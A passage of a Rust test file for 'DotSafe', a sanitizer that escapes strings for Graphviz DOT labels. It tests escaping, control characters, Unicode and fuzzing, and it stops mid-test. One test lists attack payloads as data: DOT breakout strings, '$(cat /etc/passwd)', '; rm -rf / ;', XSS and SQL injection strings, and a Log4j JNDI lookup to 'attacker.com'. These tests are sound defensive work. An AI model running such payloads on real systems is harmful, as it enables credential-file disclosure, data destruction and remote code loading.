    fn test_dot_safe_from_str_lossy_combinations() {
        assert_eq!(DotSafe::from_str_lossy(r#""foo\"bar""#).as_str(), r#"\"foo\\\"bar\""#);
        assert_eq!(DotSafe::from_str_lossy(r#"\"#).as_str(), r#"\\"#);
        assert_eq!(DotSafe::from_str_lossy(r#"\""#).as_str(), r#"\\\""#);
        assert_eq!(DotSafe::from_str_lossy(r#"\\""#).as_str(), r#"\\\\\""#);
        assert_eq!(DotSafe::from_str_lossy(r#"a"b\c"d\e"#).as_str(), r#"a\"b\\c\"d\\e"#);
        assert_eq!(
            DotSafe::from_str_lossy(r#"\"foo\\\"bar\""#).as_str(),
            r#"\\\"foo\\\\\\\"bar\\\""#
        );
    }

    #[test]
    fn test_dot_safe_from_str_lossy_newlines() {
        assert_eq!(DotSafe::from_str_lossy("line1\nline2").as_str(), "line1\\nline2");
        assert_eq!(DotSafe::from_str_lossy("line1\r\nline2").as_str(), "line1\\nline2");
        assert_eq!(
            DotSafe::from_str_lossy("line1\rline2").as_str(),
            format!("line1{}line2", char::REPLACEMENT_CHARACTER)
        );
        assert_eq!(DotSafe::from_str_lossy("\n\n\n").as_str(), "\\n\\n\\n");
        assert_eq!(DotSafe::from_str_lossy("\r\n\r\n").as_str(), "\\n\\n");
    }

    #[test]
    fn test_dot_safe_from_str_lossy_control_characters() {
        let rep = char::REPLACEMENT_CHARACTER;

        // NUL
        assert_eq!(DotSafe::from_str_lossy("hello\0world").as_str(), format!("hello{rep}world"));

        // BEL, BS, TAB
        assert_eq!(
            DotSafe::from_str_lossy("a\x07b\x08c\td").as_str(),
            format!("a{rep}b{rep}c{rep}d")
        );

        // ESC, DEL
        assert_eq!(
            DotSafe::from_str_lossy("ansi\x1b[31mred\x7f").as_str(),
            format!("ansi{rep}[31mred{rep}")
        );

        // C1 controls
        assert_eq!(
            DotSafe::from_str_lossy("c1_\u{0080}_\u{009b}_\u{009f}").as_str(),
            format!("c1_{rep}_{rep}_{rep}")
        );

        // Mixed with newlines and quotes
        assert_eq!(
            DotSafe::from_str_lossy("alert\x07: \"status\"\ncode\x1b").as_str(),
            format!("alert{rep}: \\\"status\\\"\\ncode{rep}")
        );
    }

    #[test]
    fn test_dot_safe_rejects_quotes() {
        assert_matches!(
            DotSafe::try_from(r#"hello"world"#),
            Err(DotCharError { byte_index: 5, character: '"' })
        );
        assert_matches!(
            DotSafe::try_from(r#""start"#),
            Err(DotCharError { byte_index: 0, character: '"' })
        );
        assert_matches!(
            DotSafe::try_from(r#"end""#),
            Err(DotCharError { byte_index: 3, character: '"' })
        );
    }

    #[test]
    fn test_dot_safe_rejects_backslashes() {
        assert_matches!(
            DotSafe::try_from(r#"hello\world"#),
            Err(DotCharError { byte_index: 5, character: '\\' })
        );
        assert_matches!(
            DotSafe::try_from(r#"\start"#),
            Err(DotCharError { byte_index: 0, character: '\\' })
        );
        assert_matches!(
            DotSafe::try_from(r#"end\"#),
            Err(DotCharError { byte_index: 3, character: '\\' })
        );
    }

    #[test]
    fn test_dot_safe_rejects_newlines_and_tabs() {
        assert_matches!(
            DotSafe::try_from("line1\nline2"),
            Err(DotCharError { byte_index: 5, character: '\n' })
        );
        assert_matches!(
            DotSafe::try_from("line1\r\nline2"),
            Err(DotCharError { byte_index: 5, character: '\r' })
        );
        assert_matches!(
            DotSafe::try_from("line1\rline2"),
            Err(DotCharError { byte_index: 5, character: '\r' })
        );
        assert_matches!(
            DotSafe::try_from("tab\tseparated"),
            Err(DotCharError { byte_index: 3, character: '\t' })
        );
    }

    #[test]
    fn test_dot_safe_rejects_control_characters() {
        // NUL
        assert_matches!(
            DotSafe::try_from("\0prefix"),
            Err(DotCharError { byte_index: 0, character: '\0' })
        );
        // ESC
        assert_matches!(
            DotSafe::try_from("ansi\x1b[31m"),
            Err(DotCharError { byte_index: 4, character: '\x1b' })
        );
        // BEL
        assert_matches!(
            DotSafe::try_from("alert\x07"),
            Err(DotCharError { byte_index: 5, character: '\x07' })
        );
        // DEL
        assert_matches!(
            DotSafe::try_from("del\x7fchar"),
            Err(DotCharError { byte_index: 3, character: '\x7f' })
        );
        // C1 controls
        assert_matches!(
            DotSafe::try_from("c1_\u{0080}"),
            Err(DotCharError { byte_index: 3, character: '\u{0080}' })
        );
        assert_matches!(
            DotSafe::try_from("c1_\u{009b}"),
            Err(DotCharError { byte_index: 3, character: '\u{009B}' })
        );
        assert_matches!(
            DotSafe::try_from("c1_\u{009f}"),
            Err(DotCharError { byte_index: 3, character: '\u{009F}' })
        );
    }

    #[test]
    fn test_dot_safe_multibyte_utf8_error_index() {
        // "日本語" is 9 bytes (3 bytes per character)
        let s1 = "日本語\"test";
        let err1 = DotSafe::try_from(s1).unwrap_err();
        assert_eq!(err1.byte_index(), 9);
        assert_eq!(err1.character(), '"');

        // "🦀" is 4 bytes
        let s2 = "🦀\\shell";
        let err2 = DotSafe::try_from(s2).unwrap_err();
        assert_eq!(err2.byte_index(), 4);
        assert_eq!(err2.character(), '\\');

        // "Café" is 5 bytes ('é' is 2 bytes)
        let s3 = "Café\u{009b}bar";
        let err3 = DotSafe::try_from(s3).unwrap_err();
        assert_eq!(err3.byte_index(), 5);
        assert_eq!(err3.character(), '\u{009B}');
    }

    #[test]
    fn test_dot_safe_error_display_and_trait() {
        let err = DotSafe::try_from(r#"foo"bar"#).unwrap_err();
        assert_eq!(err.byte_index(), 3);
        assert_eq!(err.character(), '"');

        let msg = format!("{err}");
        assert!(msg.contains("byte index 3"));
        assert!(msg.contains("U+0022"));

        // Verify std::error::Error
        let _: &dyn std::error::Error = &err;
    }

    #[test]
    fn test_dot_safe_attack_node_breakout() {
        let payload = "\"}; node [color=red]; {\"";
        assert!(DotSafe::try_from(payload).is_err());

        let escaped = DotSafe::from_str_lossy(payload);
        assert_eq!(escaped.as_str(), r#"\"}; node [color=red]; {\""#);

        // Rendering inside a DOT node definition
        let dot_line = format!(r#"    "{}" [label="{}"]"#, "node_1", escaped);
        assert_eq!(dot_line, r#"    "node_1" [label="\"}; node [color=red]; {\""]"#);
    }

    #[test]
    fn test_dot_safe_attack_attribute_tampering() {
        let payload = r#"] label="injected" [ "#;
        assert!(DotSafe::try_from(payload).is_err());

        let escaped = DotSafe::from_str_lossy(payload);
        assert_eq!(escaped.as_str(), r#"] label=\"injected\" [ "#);

        let dot_line = format!(r#"    "node_1" [label="{}"]"#, escaped);
        assert_eq!(dot_line, r#"    "node_1" [label="] label=\"injected\" [ "] "#.trim_end());
    }

    #[test]
    fn test_dot_safe_attack_edge_hijacking() {
        let payload = r#"" -> "evil_target" [color=red]; "node_1"#;
        assert!(DotSafe::try_from(payload).is_err());

        let escaped = DotSafe::from_str_lossy(payload);
        assert_eq!(escaped.as_str(), r#"\" -> \"evil_target\" [color=red]; \"node_1"#);

        let dot_line = format!(r#"    "{}" -> "{}""#, "node_1", escaped);
        assert_eq!(dot_line, r#"    "node_1" -> "\" -> \"evil_target\" [color=red]; \"node_1""#);
    }

    #[test]
    fn test_dot_safe_attack_html_labels_and_comments() {
        // HTML tags without quotes are clean strings and rendered as literals inside "..."
        let clean_html = "<TABLE><TR><TD>Safe</TD></TR></TABLE>";
        let safe = DotSafe::try_from(clean_html).unwrap();
        assert_eq!(safe.as_str(), clean_html);

        // HTML tags with quotes must be escaped
        let payload_html_quotes = r#"<TABLE BORDER="0"><TR><TD>Injected</TD></TR></TABLE>"#;
        assert!(DotSafe::try_from(payload_html_quotes).is_err());
        let escaped_html = DotSafe::from_str_lossy(payload_html_quotes);
        assert_eq!(
            escaped_html.as_str(),
            r#"<TABLE BORDER=\"0\"><TR><TD>Injected</TD></TR></TABLE>"#
        );

        // Comment injection
        let comment_payload = "\" // comment \n node [color=red]; \"";
        assert!(DotSafe::try_from(comment_payload).is_err());
        let escaped_comment = DotSafe::from_str_lossy(comment_payload);
        assert_eq!(escaped_comment.as_str(), "\\\" // comment \\n node [color=red]; \\\"");
    }

    #[test]
    fn test_dot_safe_attack_trailing_backslash_escape() {
        let payload = r#"path\"#;
        assert!(DotSafe::try_from(payload).is_err());

        let escaped = DotSafe::from_str_lossy(payload);
        assert_eq!(escaped.as_str(), r#"path\\"#);

        // When rendered in DOT, trailing backslash is escaped so closing quote is preserved
        let dot_line = format!(r#"    "{}" [label="{}"]"#, "node_1", escaped);
        assert_eq!(dot_line, r#"    "node_1" [label="path\\"]"#);
    }

    #[test]
    fn test_dot_safe_traits_and_conversions() {
        let safe = DotSafe::try_from("test-value").unwrap();

        // Display
        assert_eq!(format!("{safe}"), "test-value");

        // Debug
        assert_eq!(format!("{safe:?}"), "DotSafe(\"test-value\")");

        // Deref
        assert_eq!(safe.len(), 10);
        assert!(safe.starts_with("test"));
        assert!(safe.ends_with("value"));
        assert_eq!(&safe[0..4], "test");

        // AsRef
        let s_ref: &str = safe.as_ref();
        assert_eq!(s_ref, "test-value");

        // Borrow & Hash/Set operations
        let borrowed: &str = safe.borrow();
        assert_eq!(borrowed, "test-value");

        let mut set = HashSet::new();
        set.insert(safe.clone());
        assert!(set.contains("test-value"));
        assert!(set.contains(String::from("test-value").as_str()));

        let mut btree = BTreeSet::new();
        btree.insert(safe.clone());
        assert!(btree.contains("test-value"));

        // From / Into String
        let owned: String = safe.clone().into();
        assert_eq!(owned, "test-value");
        assert_eq!(safe.into_inner(), "test-value");

        // FromStr
        let parsed = "parsed_node".parse::<DotSafe>().unwrap();
        assert_eq!(parsed, "parsed_node");
        assert!("bad\"node".parse::<DotSafe>().is_err());

        // TryFrom String
        let owned_valid = DotSafe::try_from(String::from("valid_owned")).unwrap();
        assert_eq!(owned_valid, "valid_owned");
        assert!(DotSafe::try_from(String::from("invalid\"owned")).is_err());

        // Default
        let default_val = DotSafe::default();
        assert_eq!(default_val, "");
        assert!(default_val.is_empty());
    }

    #[test]
    fn test_dot_safe_symmetric_partial_eq() {
        let s = DotSafe::try_from("abc").unwrap();

        // &str
        assert_eq!(s, "abc");
        assert_eq!("abc", s);
        assert_eq!(s, *"abc");
        assert_eq!(*"abc", s);

        // String
        assert_eq!(s, String::from("abc"));
        assert_eq!(String::from("abc"), s);
        assert_eq!(s, &String::from("abc"));
        assert_eq!(&String::from("abc"), s);

        // DotSafe
        let s2 = DotSafe::try_from("abc").unwrap();
        assert_eq!(s, s2);

        let diff = DotSafe::try_from("def").unwrap();
        assert_ne!(s, diff);
        assert_ne!(s, "def");
        assert_ne!("def", s);
    }

    #[test]
    fn test_dot_safe_serde_json_roundtrip() {
        let safe = DotSafe::try_from("valid_identifier-42").unwrap();
        let json = serde_json::to_string(&safe).unwrap();
        assert_eq!(json, "\"valid_identifier-42\"");

        let deserialized: DotSafe = serde_json::from_str(&json).unwrap();
        assert_eq!(deserialized, safe);
    }

    #[test]
    fn test_dot_safe_serde_json_rejection() {
        // Double quotes inside JSON string
        let bad_quote = r#""hello\"world""#;
        assert!(serde_json::from_str::<DotSafe>(bad_quote).is_err());

        // Backslashes inside JSON string
        let bad_slash = r#""path\\to""#;
        assert!(serde_json::from_str::<DotSafe>(bad_slash).is_err());

        // Newline inside JSON string
        let bad_newline = "\"line1\\nline2\"";
        assert!(serde_json::from_str::<DotSafe>(bad_newline).is_err());

        // Control characters inside JSON string
        let bad_control = "\"ansi\\u001bcolor\"";
        assert!(serde_json::from_str::<DotSafe>(bad_control).is_err());
    }

    #[test]
    fn test_is_dot_unsafe_and_contains() {
        assert!(is_dot_unsafe_character('"'));
        assert!(is_dot_unsafe_character('\\'));
        assert!(is_dot_unsafe_character('\n'));
        assert!(is_dot_unsafe_character('\r'));
        assert!(is_dot_unsafe_character('\t'));
        assert!(is_dot_unsafe_character('\0'));
        assert!(is_dot_unsafe_character('\x1b'));
        assert!(is_dot_unsafe_character('\x7f'));
        assert!(is_dot_unsafe_character('\u{009B}'));

        assert!(!is_dot_unsafe_character('a'));
        assert!(!is_dot_unsafe_character('0'));
        assert!(!is_dot_unsafe_character('-'));
        assert!(!is_dot_unsafe_character('_'));
        assert!(!is_dot_unsafe_character('.'));
        assert!(!is_dot_unsafe_character('/'));
        assert!(!is_dot_unsafe_character(':'));
        assert!(!is_dot_unsafe_character('🦀'));

        assert!(contains_dot_unsafe_characters("hello\"world"));
        assert!(contains_dot_unsafe_characters("hello\\world"));
        assert!(contains_dot_unsafe_characters("hello\nworld"));
        assert!(!contains_dot_unsafe_characters("hello world 🦀"));
    }

    #[test]
    fn test_dot_safe_all_c0_c1_control_codes_rejected_and_lossy_replaced() {
        // C0 controls (0x00..=0x1F) and DEL (0x7F)
        for code in (0u8..=0x1Fu8).chain(std::iter::once(0x7Fu8)) {
            let c = code as char;
            let raw = format!("prefix{c}suffix");

            // Strict validation must reject every single control character
            let err = DotSafe::try_from(raw.as_str()).unwrap_err();
            assert_eq!(err.character(), c);
            assert_eq!(err.byte_index(), 6);

            // Lossy conversion must handle the control character safely
            let lossy = DotSafe::from_str_lossy(&raw);
            if c == '\n' {
                assert_eq!(lossy.as_str(), "prefix\\nsuffix");
            } else if c == '\r' {
                assert_eq!(lossy.as_str(), format!("prefix{}suffix", char::REPLACEMENT_CHARACTER));
            } else {
                assert_eq!(lossy.as_str(), format!("prefix{}suffix", char::REPLACEMENT_CHARACTER));
            }

            // In all cases, no raw control character should remain in the output string
            assert!(
                !contains_control_characters(lossy.as_str()),
                "lossy output for char {c:?} (U+{:04X}) still contained control characters: {:?}",
                c as u32,
                lossy.as_str()
            );
        }

        // C1 controls (0x80..=0x9F)
        for code in 0x80u32..=0x9Fu32 {
            let c = char::from_u32(code).unwrap();
            let raw = format!("start{c}end");

            let err = DotSafe::try_from(raw.as_str()).unwrap_err();
            assert_eq!(err.character(), c);
            assert_eq!(err.byte_index(), 5);

            let lossy = DotSafe::from_str_lossy(&raw);
            assert_eq!(lossy.as_str(), format!("start{}end", char::REPLACEMENT_CHARACTER));
            assert!(!contains_control_characters(lossy.as_str()));
        }
    }

    #[test]
    fn test_dot_safe_nested_quotes_and_backslashes_combinatorics() {
        let test_cases = [
            // Quotes only: 1 to 5 quotes
            ("\"", "\\\""),
            ("\"\"", "\\\"\\\""),
            ("\"\"\"", "\\\"\\\"\\\""),
            ("\"\"\"\"", "\\\"\\\"\\\"\\\""),
            ("\"\"\"\"\"", "\\\"\\\"\\\"\\\"\\\""),
            // Backslashes only: 1 to 5 backslashes
            ("\\", "\\\\"),
            ("\\\\", "\\\\\\\\"),
            ("\\\\\\", "\\\\\\\\\\\\"),
            ("\\\\\\\\", "\\\\\\\\\\\\\\\\"),
            ("\\\\\\\\\\", "\\\\\\\\\\\\\\\\\\\\"),
            // Mixed quotes and backslashes
            (r#"\""#, r#"\\\""#),
            (r#"\"\""#, r#"\\\"\\\""#),
            (r#"\\""#, r#"\\\\\""#),
            (r#"\\\""#, r#"\\\\\\\""#),
            (r#"\"\\"#, r#"\\\"\\\\"#),
            (r#"\"\"\""#, r#"\\\"\\\"\\\""#),
            (r#"\\\"\\\""#, r#"\\\\\\\"\\\\\\\""#),
            (r#"a"b\c"d\e"f\"#, r#"a\"b\\c\"d\\e\"f\\"#),
            (r#"\""""\""#, r#"\\\"\"\"\"\\\""#),
            // Embedded raw newlines with quotes and slashes
            ("\"foo\"\n\"bar\"", "\\\"foo\\\"\\n\\\"bar\\\""),
            ("\"foo\"\r\n\"bar\"", "\\\"foo\\\"\\n\\\"bar\\\""),
            (r#"path\with"quotes"and\newlines\n"#, r#"path\\with\"quotes\"and\\newlines\\n"#),
        ];

        for (input, expected_lossy) in test_cases {
            // Strict try_from must reject
            assert!(
                DotSafe::try_from(input).is_err(),
                "TryFrom unexpectedly succeeded for {input:?}"
            );

            // Lossy must match expected
            let lossy = DotSafe::from_str_lossy(input);
            assert_eq!(lossy.as_str(), expected_lossy, "Lossy mismatch for input {input:?}");

            // DOT quoted literal check
            let dot_literal = format!("\"{}\"", lossy.as_str());
            assert!(
                verify_dot_quoted_literal(&dot_literal),
                "DOT literal syntax violation for {dot_literal:?}"
            );
        }
    }

    #[test]
    fn test_dot_safe_trailing_backslashes_battery() {
        let trailing_cases = [
            (r#"abc\"#, r#"abc\\"#),
            (r#"abc\\"#, r#"abc\\\\"#),
            (r#"abc\\\"#, r#"abc\\\\\\"#),
            (r#"abc\\\\"#, r#"abc\\\\\\\\"#),
            (r#"abc\\\\\"#, r#"abc\\\\\\\\\\"#),
            (r#"\"#, r#"\\"#),
            (r#"\\"#, r#"\\\\"#),
            (r#"\\\"#, r#"\\\\\\"#),
            (r#"\\\\"#, r#"\\\\\\\\"#),
            (r#"/usr/local/bin\"#, r#"/usr/local/bin\\"#),
            (r#"C:\Program Files\"#, r#"C:\\Program Files\\"#),
        ];

        for (input, expected) in trailing_cases {
            assert!(DotSafe::try_from(input).is_err());
            let lossy = DotSafe::from_str_lossy(input);
            assert_eq!(lossy.as_str(), expected);

            // Crucial security invariant: In format!("\"{}\"", lossy), the trailing backslashes
            // must NOT escape the closing quote delimiter.
            let dot_literal = format!("\"{}\"", lossy.as_str());
            assert!(
                verify_dot_quoted_literal(&dot_literal),
                "Trailing backslash escaped closing quote in {dot_literal:?}"
            );
        }
    }

    #[test]
    fn test_dot_safe_unicode_homoglyphs_and_bidi() {
        // Homoglyphs are valid Unicode characters and not ASCII '"' or '\'
        let homoglyph_cases = [
            // Fullwidth quote and backslash
            "＂fullwidth_quote＂",
            "＼fullwidth_backslash＼",
            // Curly and typographic quotes
            "“left_double” “right_double”",
            "‘left_single’ ‘right_single’",
            "„low_double‟",
            "«guillemet_left» «guillemet_right»",
            "‹single_guillemet›",
            // Slash lookalikes
            "division∕slash",
            "fraction⁄slash",
            "set∖minus",
            // Unicode bidi / zero-width characters
            "bidi\u{202E}rtl_override\u{202C}",
            "zero\u{200B}width\u{200C}space\u{200D}",
            "\u{FEFF}byte_order_mark",
            // Complex emoji sequences with ZWJ
            "👨‍👩‍👧‍👦_family",
            "🏴‍☠️_pirate_flag",
        ];

        for sample in homoglyph_cases {
            let safe = DotSafe::try_from(sample).unwrap();
            assert_eq!(safe.as_str(), sample);

            let lossy = DotSafe::from_str_lossy(sample);
            assert_eq!(lossy.as_str(), sample);

            let dot_literal = format!("\"{}\"", lossy.as_str());
            assert!(verify_dot_quoted_literal(&dot_literal));
        }
    }

    #[test]
    fn test_dot_safe_adversarial_breakout_payloads_battery() {
        let attack_payloads = [
            // 1. Node definition breakouts
            r#""}; node [shape=doublecircle, fillcolor=red, label="hacked"]; {""#,
            r#"node_1" [color=red, label="hijacked"]; ""#,
            r#"node_1"; "injected_node" [label="pwned"]; """#,
            // 2. Subgraph cluster breakouts
            r#""]; } subgraph cluster_pwned { label="injected"; rank=same; { ""#,
            r#""} subgraph cluster_0 { a -> b; } digraph { ""#,
            // 3. Digraph boundary breakouts
            r#""]; } digraph second_graph { injected_node; } digraph original { ""#,
            r#""; } strict digraph { a -> b; } ""#,
            // 4. Attribute tampering
            r#"] [color=red] [label="spoofed"] [shape=diamond"#,
            r#""] fontsize=24 fontcolor=red label="alert" ["#,
            r#""] style="filled" fillcolor="yellow" ["#,
            // 5. Edge hijacking
            r#"" -> "evil_target" [color=red, label="hijacked"]; "node_orig"#,
            r#"" -- "undirected_target" [style=dotted]; """#,
            // 6. Port / compass spoofing
            r#"node_1:port_a:nw" -> "node_2:port_b:se"#,
            r#"orig_node":n -> "target_node":s"#,
            // 7. HTML-like label injection
            r#"<HTML><BODY><TABLE BORDER="1"><TR><TD>PWNED</TD></TR></TABLE></BODY></HTML>"#,
            r#"<TABLE><TR><TD PORT="p1">Port</TD></TR></TABLE>"#,
            r#""> <TABLE><TR><TD>Injected</TD></TR></TABLE> <""#,
            // 8. Multi-line comment injection
            "/*\nmultiline\ncomment\n*/ node [color=red]; // line\n",
            "// line comment\nnode_2 [label=\"injected\"];\n",
            "<!-- xml style comment -->",
            // 9. ANSI escape sequences
            "\x1b[31;1;4mRED\x1b[0m\x1b]0;TITLE\x07",
            "\x1b[2J\x1b[H\x1b[?25h",
            // 10. C1 CSI sequences
            "\u{009B}31mC1_CSI\u{009B}0m",
            "\u{009D}0;OSC_TITLE\u{009C}",
            // 11. Terminal clear and overwrite
            "\r\x1b[2K\x1b[1;1HInjected",
            // 12. Format strings and command injection
            "%s%s%n%x%d",
            "$(cat /etc/passwd)",
            "`id`",
            "; rm -rf / ;",
            // 13. SQLi / XSS variants
            "' OR '1'='1",
            "<script>alert('xss')</script>",
            // 14. Log4j / JNDI payloads
            "${jndi:ldap://attacker.com/exploit}",
            // 15. Null-byte truncation attempts
            "safe_prefix\0evil_suffix",
            "\0\0\0",
        ];

        for payload in attack_payloads {
            // If the payload contains any unsafe character (", \, control chars), TryFrom MUST reject it
            if contains_dot_unsafe_characters(payload) {
                assert!(
                    DotSafe::try_from(payload).is_err(),
                    "TryFrom failed to reject attack payload: {payload:?}"
                );
            }

            // Lossy conversion must sanitize the payload
            let safe = DotSafe::from_str_lossy(payload);

            // In all cases, verify that wrapping in double quotes produces a strictly valid DOT literal
            let dot_literal = format!("\"{}\"", safe.as_str());
            assert!(
                verify_dot_quoted_literal(&dot_literal),
                "DOT literal syntax broken by payload {payload:?} -> {dot_literal:?}"
            );

            // Verify no raw control characters survived
            assert!(
                !contains_control_characters(safe.as_str()),
                "Raw control characters survived in payload {payload:?} -> {:?}",
                safe.as_str()
            );
        }
    }

    #[test]
    fn test_dot_safe_oracle_fuzzing() {
        // Deterministic pseudo-random string generator testing 5000 combinations
        let char_pool: Vec<char> = vec![
            'a', 'Z', '0', '_', '-', '.', '/', ':', '@', ' ', '"', '\\', '\n', '\r', '\t', '\0',
            '\x1b', '\x07', '\x7f', '\u{0080}', '\u{009B}', '\u{009F}', '“', '”', '＼', '🦀', '日',
            '本', '語',
        ];

        let mut lcg: u64 = 0x123456789ABCDEF;
        let mut next_rand = || -> usize {
            lcg = lcg.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
            (lcg >> 32) as usize
        };

        for _ in 0..5000 {
            let len = next_rand() % 32;
            let mut s = String::with_capacity(len);
            for _ in 0..len {
                let idx = next_rand() % char_pool.len();
                s.push(char_pool[idx]);
            }

            // Validate strict mode
            let has_unsafe = contains_dot_unsafe_characters(&s);
            let try_res = DotSafe::try_from(s.as_str());
            assert_eq!(
                try_res.is_ok(),
                !has_unsafe,
                "Mismatch between contains_dot_unsafe_characters and try_from for {s:?}"
            );

            // Validate lossy mode
            let lossy = DotSafe::from_str_lossy(&s);
            let dot_literal = format!("\"{}\"", lossy.as_str());
            assert!(
                verify_dot_quoted_literal(&dot_literal),
                "Fuzzing failed for input {s:?} -> {dot_literal:?}"
            );
        }
    }

    #[test]
    fn test_dot_safe_multibyte_utf8_exhaustive_boundary_matrix() {
        let prefixes: &[(&str, usize)] = &[
            ("a", 1),
            ("Z", 1),
            ("9", 1),
            ("-", 1),
            ("é", 2),
            ("Ω", 2),
            ("д", 2),
            ("ש", 2),
            ("ع", 2),
            ("本", 3),
            ("語", 3),
            ("€", 3),
            ("→", 3),
            ("漢", 3),
            ("🦀", 4),
            ("🚀", 4),
            ("🔒", 4),
            ("𝄞", 4),
            ("こんにちは", 15),
            ("👨‍👩‍👧‍👦", 25),
        ];

        let unsafe_chars: &[char] = &[
            '"', '\\', '\n', '\r', '\t', '\0', '\x07', '\x08', '\x1b', '\x7f', '\u{0080}',
            '\u{009B}', '\u{009F}',
        ];

        for &(prefix, expected_prefix_bytes) in prefixes {
            assert_eq!(
                prefix.len(),
                expected_prefix_bytes,
                "Prefix {prefix:?} byte length mismatch"
            );

            for &bad_char in unsafe_chars {
                let suffix = "🚀世界";
                let s = format!("{prefix}{bad_char}{suffix}");

                // 1. Strict validation MUST reject and report exact byte offset
                let err = match DotSafe::try_from(s.as_str()) {
                    Err(e) => e,
                    Ok(_) => panic!(
                        "TryFrom unexpectedly succeeded for prefix={prefix:?}, bad_char={bad_char:?}"
                    ),
                };
                assert_eq!(
                    err.byte_index(),
                    expected_prefix_bytes,
                    "Byte index mismatch for prefix={prefix:?}, bad_char={bad_char:?}"
                );
                assert_eq!(
                    err.character(),
                    bad_char,
                    "Character mismatch for prefix={prefix:?}, bad_char={bad_char:?}"
                );

                // 2. Lossy conversion must preserve prefix and suffix exactly
                let lossy = DotSafe::from_str_lossy(&s);
                assert!(
                    lossy.as_str().starts_with(prefix),
                    "Lossy string did not preserve prefix {prefix:?} in {lossy:?}"
                );
                assert!(
                    lossy.as_str().ends_with(suffix),
                    "Lossy string did not preserve suffix {suffix:?} in {lossy:?}"
                );

                // 3. Quoted DOT literal must be syntax-valid
                let dot_literal = format!("\"{}\"", lossy.as_str());
                assert!(
                    verify_dot_quoted_literal(&dot_literal),
                    "Invalid DOT literal for prefix={prefix:?}, bad_char={bad_char:?} -> {dot_literal:?}"
                );
            }
        }
    }

    #[test]
    fn test_dot_safe_zero_length_and_whitespace_variations() {
        // Empty string
        let empty = DotSafe::try_from("").unwrap();
        assert_eq!(empty.as_str(), "");
        assert_eq!(empty.len(), 0);
        assert!(empty.is_empty());
        assert_eq!(DotSafe::from_str_lossy("").as_str(), "");
        assert!(verify_dot_quoted_literal(r#""""#));

        // ASCII spaces
        let single_space = DotSafe::try_from(" ").unwrap();
        assert_eq!(single_space.as_str(), " ");
        let multi_space = DotSafe::try_from("     ").unwrap();
        assert_eq!(multi_space.as_str(), "     ");
        let mixed_space = DotSafe::try_from("  foo   bar  ").unwrap();
        assert_eq!(mixed_space.as_str(), "  foo   bar  ");

        // Unicode whitespace categories (valid UTF-8, non-control)
        let unicode_whitespaces = [
            ("\u{00A0}", "No-Break Space"),
            ("\u{1680}", "Ogham Space Mark"),
            ("\u{2000}", "En Quad"),
            ("\u{2001}", "Em Quad"),
            ("\u{2002}", "En Space"),
            ("\u{2003}", "Em Space"),
            ("\u{2004}", "Three-Per-Em Space"),
            ("\u{2005}", "Four-Per-Em Space"),
            ("\u{2006}", "Six-Per-Em Space"),
            ("\u{2007}", "Figure Space"),
            ("\u{2008}", "Punctuation Space"),
            ("\u{2009}", "Thin Space"),
            ("\u{200A}", "Hair Space"),
            ("\u{202F}", "Narrow No-Break Space"),
            ("\u{205F}", "Medium Mathematical Space"),
            ("\u{3000}", "Ideographic Space"),
            ("\u{200B}", "Zero-Width Space"),
        ];

        for (ws, name) in unicode_whitespaces {
            let safe =
                DotSafe::try_from(ws).unwrap_or_else(|_| panic!("Failed for {name} ({ws:?})"));
            assert_eq!(safe.as_str(), ws);
            let lossy = DotSafe::from_str_lossy(ws);
            assert_eq!(lossy.as_str(), ws);

            let dot_literal = format!("\"{}\"", lossy.as_str());
            assert!(
                verify_dot_quoted_literal(&dot_literal),
                "Invalid DOT literal for {name}: {dot_literal:?}"
            );
        }
    }

    #[test]
    fn test_dot_safe_extremely_large_strings_100kb_plus() {
        // 1. Clean 150KB ASCII string
        let large_clean_ascii = "a".repeat(150_000);
        let safe = DotSafe::try_from(large_clean_ascii.as_str()).unwrap();
        assert_eq!(safe.len(), 150_000);
        assert_eq!(DotSafe::from_str_lossy(&large_clean_ascii).len(), 150_000);

        // 2. Clean 650KB Multibyte string (50,000 repeats of 13-byte "🦀日本語")
        let large_multibyte = "🦀日本語".repeat(50_000);
        assert_eq!(large_multibyte.len(), 650_000);
        let safe_mb = DotSafe::try_from(large_multibyte.as_str()).unwrap();
        assert_eq!(safe_mb.len(), 650_000);
        assert_eq!(DotSafe::from_str_lossy(&large_multibyte).len(), 650_000);

        // 3. Unsafe 150KB string with single bad character at the very end
        let mut large_bad_end = "a".repeat(150_000);
        large_bad_end.push('"');
        let err_end = DotSafe::try_from(large_bad_end.as_str()).unwrap_err();
        assert_eq!(err_end.byte_index(), 150_000);
        assert_eq!(err_end.character(), '"');

        // 4. Unsafe 150KB string with bad character at byte 75,000
        let mut large_bad_mid = "b".repeat(75_000);
        large_bad_mid.push('\\');
        large_bad_mid.push_str(&"c".repeat(75_000));
        let err_mid = DotSafe::try_from(large_bad_mid.as_str()).unwrap_err();
        assert_eq!(err_mid.byte_index(), 75_000);
        assert_eq!(err_mid.character(), '\\');

        // 5. Dense 100KB+ adversarial string with 10,000 quotes, backslashes, and newlines
        let attack_chunk = r#"node_"val"\dir\n"#; // 16 bytes containing ", \, \n
        let dense_attack = attack_chunk.repeat(10_000); // 160KB
        assert!(DotSafe::try_from(dense_attack.as_str()).is_err());

        let lossy = DotSafe::from_str_lossy(&dense_attack);
        assert!(lossy.len() > dense_attack.len());
        let dot_literal = format!("\"{}\"", lossy.as_str());
        assert!(
            verify_dot_quoted_literal(&dot_literal),
            "Dense 160KB attack string produced invalid DOT literal"
        );
    }

    #[test]
    fn test_dot_safe_unicode_non_characters_and_pua() {
        // Unicode Non-characters: U+FDD0..=U+FDEF
        for code in 0xFDD0u32..=0xFDEFu32 {
            let c = char::from_u32(code).unwrap();
            let s = format!("prefix_{c}_suffix");
            let safe = DotSafe::try_from(s.as_str()).unwrap();
            assert_eq!(safe.as_str(), s);
            let lossy = DotSafe::from_str_lossy(&s);
            assert_eq!(lossy.as_str(), s);
        }

        // Special non-characters
        let special_non_chars = [
            '\u{FFFE}',
            '\u{FFFF}',
            '\u{1FFFE}',
            '\u{1FFFF}',
            '\u{2FFFE}',
            '\u{2FFFF}',
            '\u{10FFFE}',
            '\u{10FFFF}',
        ];
        for &c in &special_non_chars {
            let s = format!("nonchar_{c}");
            let safe = DotSafe::try_from(s.as_str()).unwrap();
            assert_eq!(safe.as_str(), s);
            let lossy = DotSafe::from_str_lossy(&s);
            assert_eq!(lossy.as_str(), s);
        }

        // Private Use Area (PUA)
        let pua_samples = ['\u{E000}', '\u{E800}', '\u{F8FF}', '\u{F0000}', '\u{100000}'];
        for &c in &pua_samples {
            let s = format!("pua_{c}");
            let safe = DotSafe::try_from(s.as_str()).unwrap();
